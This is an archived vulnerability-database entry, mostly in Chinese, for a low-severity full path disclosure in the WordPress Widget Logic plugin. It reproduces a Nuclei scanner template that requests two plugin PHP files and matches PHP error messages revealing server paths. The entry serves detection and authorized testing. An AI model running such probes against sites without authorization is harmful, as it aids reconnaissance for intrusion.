---
title: 'wp-widget-logic-fpd: WordPress Widget Logic - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: wp widget logic fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-widget-logic-fpd.yaml
biupoc_url: https://poc.biu.life/ti/DSAi6Kw1X1LFKKqvvcMyrHYR23Lo45k4F9Rmpc7_Yn0iQ1a2g7NuLibohBIja_el7firpW3onVeVJcc-_voEkAaeAqVxwgKNnSmX-LFigabX2XVj
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/2edaec9e3f7e6605c1678c0b47d32321f93b4bd7
- https://github.com/projectdiscovery/nuclei-templates
- https://wpscan.com/plugin/widget-logic/
- https://patchstack.com/database/wordpress/plugin/widget-logic
- https://widgetlogic.org/
- https://secupress.me/blog/widget-logic-and-the-undesired-javascript-injection/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/widget-logic
---

# wp-widget-logic-fpd: WordPress Widget Logic - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DSAi6Kw1X1LFKKqvvcMyrHYR23Lo45k4F9Rmpc7_Yn0iQ1a2g7NuLibohBIja_el7firpW3onVeVJcc-_voEkAaeAqVxwgKNnSmX-LFigabX2XVj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp widget logic fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Widget Logic plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-widget-logic-fpd

info:
  name: WordPress Widget Logic - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Widget Logic plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/widget-logic/
  metadata:
    max-request: 1
    verified: false
    publicwww-query: "/plugins/widget-logic/"
  tags: debug,wordpress,fpd,vuln,widget-logic,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/widget-logic/widget_logic_admin_options.php"
      - "{{BaseURL}}/wp-content/plugins/widget-logic/widget-logic.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "plugins/widget-logic")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022041035fd20e5a3d0d3b822d1b488ccc055535ed289e8020450b06795a3fdb0673022100dbc3ea292c4950d5bbb3a7c7df8c1b87411e9b9931ae8058107d6b8ac01461d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-widget-logic-fpd-wordpress-widget-logic-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-widget-logic-fpd-wordpress-widget-logic-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-widget-logic-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/2edaec9e3f7e6605c1678c0b47d32321f93b4bd7
- https://github.com/projectdiscovery/nuclei-templates
- https://wpscan.com/plugin/widget-logic/
- https://patchstack.com/database/wordpress/plugin/widget-logic
- https://widgetlogic.org/
- https://secupress.me/blog/widget-logic-and-the-undesired-javascript-injection/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/widget-logic
